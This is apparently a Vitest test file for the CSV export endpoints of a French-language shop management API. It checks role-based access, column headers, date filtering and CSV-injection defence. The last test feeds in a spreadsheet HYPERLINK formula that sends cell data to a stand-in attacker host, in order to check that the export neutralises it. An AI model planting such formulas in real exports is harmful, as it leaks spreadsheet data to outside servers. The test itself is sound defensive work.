import { describe, it, expect } from "vitest";
import request from "supertest";
import { app } from "../src/app";
import { createEmployee, createClient, createArticle, getTestShop } from "./helpers";
import { prisma } from "../src/prisma";

describe("CSV exports", () => {
  it("blocks CAISSIER from all three export endpoints", async () => {
    const { token } = await createEmployee("CAISSIER");
    for (const path of ["/api/orders/export", "/api/payments/export", "/api/expenses/export"]) {
      const res = await request(app).get(path).set("Authorization", `Bearer ${token}`);
      expect(res.status).toBe(403);
    }
  });

  it("exports orders as a BOM-prefixed CSV with the expected columns", async () => {
    const { token } = await createEmployee("GERANT");
    const client = await createClient({ name: "Fatou Diop" });
    const article = await createArticle({ price: 500 });
    await request(app)
      .post("/api/orders")
      .set("Authorization", `Bearer ${token}`)
      .send({ clientId: client.id, items: [{ articleId: article.id, quantity: 2 }] });

    const res = await request(app)
      .get("/api/orders/export")
      .set("Authorization", `Bearer ${token}`);

    expect(res.status).toBe(200);
    expect(res.headers["content-type"]).toContain("text/csv");
    expect(res.text.charCodeAt(0)).toBe(0xfeff);
    const body = res.text.slice(1);
    expect(body).toContain("Référence,Date,Client,Téléphone,Statut,Total,Payé,Reste dû");
    expect(body).toContain("Fatou Diop");
    expect(body).toContain("1000"); // 2 x 500
  });

  it("exports payments as CSV", async () => {
    const { token } = await createEmployee("ADMIN");
    const client = await createClient();
    const article = await createArticle({ price: 1000 });
    const order = await request(app)
      .post("/api/orders")
      .set("Authorization", `Bearer ${token}`)
      .send({ clientId: client.id, items: [{ articleId: article.id, quantity: 1 }] });
    await request(app)
      .post("/api/payments")
      .set("Authorization", `Bearer ${token}`)
      .send({ orderId: order.body.id, amount: 1000, method: "CARTE" });

    const res = await request(app)
      .get("/api/payments/export")
      .set("Authorization", `Bearer ${token}`);

    expect(res.status).toBe(200);
    const body = res.text.slice(1);
    expect(body).toContain("Date,Commande,Client,Montant,Méthode");
    expect(body).toContain(order.body.reference);
    expect(body).toContain("CARTE");
  });

  it("exports expenses as CSV", async () => {
    const { token } = await createEmployee("ADMIN");
    await request(app)
      .post("/api/expenses")
      .set("Authorization", `Bearer ${token}`)
      .send({ label: "Loyer août", category: "Loyer", amount: 100000 });

    const res = await request(app)
      .get("/api/expenses/export")
      .set("Authorization", `Bearer ${token}`);

    expect(res.status).toBe(200);
    const body = res.text.slice(1);
    expect(body).toContain("Date,Libellé,Catégorie,Montant,Employé,Note");
    expect(body).toContain("Loyer août");
    expect(body).toContain("100000");
  });

  it("filters by date range, excluding rows outside it", async () => {
    const { token, employee } = await createEmployee("ADMIN");
    const yesterday = new Date();
    yesterday.setDate(yesterday.getDate() - 1);
    const tomorrow = new Date();
    tomorrow.setDate(tomorrow.getDate() + 1);
    const tenDaysAgo = new Date();
    tenDaysAgo.setDate(tenDaysAgo.getDate() - 10);

    await prisma.expense.create({
      data: {
        label: "Ancienne dépense",
        amount: 500,
        employeeId: employee.id,
        date: tenDaysAgo,
        shopId: (await getTestShop()).id,
      },
    });
    await request(app)
      .post("/api/expenses")
      .set("Authorization", `Bearer ${token}`)
      .send({ label: "Dépense du jour", amount: 700 });

    const res = await request(app)
      .get(`/api/expenses/export?from=${yesterday.toISOString()}&to=${tomorrow.toISOString()}`)
      .set("Authorization", `Bearer ${token}`);

    const body = res.text.slice(1);
    expect(body).toContain("Dépense du jour");
    expect(body).not.toContain("Ancienne dépense");
  });

  it("neutralises spreadsheet formulas coming from user input (CSV injection)", async () => {
    const { token } = await createEmployee("ADMIN");
    await request(app)
      .post("/api/expenses")
      .set("Authorization", `Bearer ${token}`)
      .send({
        label: '=HYPERLINK("http://attaquant/?x="&A1,"Facture")',
        category: "Autre",
        amount: 100,
      });

    const res = await request(app)
      .get("/api/expenses/export")
      .set("Authorization", `Bearer ${token}`);

    const body = res.text.slice(1);
    // The leading apostrophe is what makes Excel/LibreOffice treat the cell
    // as text instead of executing it.
    expect(body).toContain("'=HYPERLINK");
    expect(body).not.toMatch(/,=HYPERLINK/);
  });
});
